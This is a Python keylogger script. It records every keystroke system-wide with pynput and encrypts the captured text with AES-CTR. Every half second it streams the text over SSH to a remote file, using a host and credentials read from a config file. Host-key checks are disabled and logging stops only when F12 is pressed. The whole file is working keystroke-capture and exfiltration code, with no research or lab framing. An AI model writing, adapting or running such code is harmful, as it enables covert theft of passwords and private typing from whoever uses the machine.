import io
import time
import threading
import configparser
from pynput import keyboard
from datetime import datetime
from pathlib import Path
import paramiko
import base64
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
config = configparser.ConfigParser()
config.read("config.txt")

remote_file_base = Path(config["SSH"]["remote_file"])
remote_file = str(remote_file_base.parent / f"{timestamp}_{remote_file_base.name}")
host        = config["SSH"]["host"]
username    = config["SSH"]["username"]
password    = config["SSH"]["password"]

key = base64.b64decode(config["ENCRYPTION"]["KEY"])
iv  = base64.b64decode(config["ENCRYPTION"]["iv"])

encryptor = Cipher(algorithms.AES(key), modes.CTR(iv)).encryptor()

running = True
buffer  = io.StringIO()
lock    = threading.Lock()


def on_press(key):
    global running
    if key == keyboard.Key.f12:
        running = False
        print("Ending procedure initiated.")
        return

    try:
        ch = key.char
        if ch is None:
            return
    except AttributeError:
        if key == keyboard.Key.space:
            ch = " "
        elif key == keyboard.Key.enter:
            ch = "\n<enter>\n"
        else:
            return

    with lock:
        buffer.write(ch)

listener = keyboard.Listener(on_press=on_press)
listener.start()


ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
ssh.connect(hostname=host, username=username, password=password)


stdin, stdout, stderr = ssh.exec_command(f"cat >> '{remote_file}'")
channel = stdin.channel

try:
    while running:
        with lock:
            data = buffer.getvalue()
            buffer.seek(0)
            buffer.truncate(0)

        if data:
            encrypted = encryptor.update(data.encode("utf-8"))
            channel.sendall(encrypted)

        time.sleep(0.5)
finally:
    print("1. closing stdin...")
    try:
        stdin.close()
    except Exception as e:
        print("stdin err:", e)

    print("2. closing channel...")
    try:
        channel.close()
    except Exception as e:
        print("channel err:", e)

    print("3. closing ssh...")
    try:
        ssh.close()
    except Exception as e:
        print("ssh err:", e)

    print("4. stopping listener...")
    listener.stop()
    listener.join(timeout=2)

    print("5. done. Finally.")
    os._exit(0)
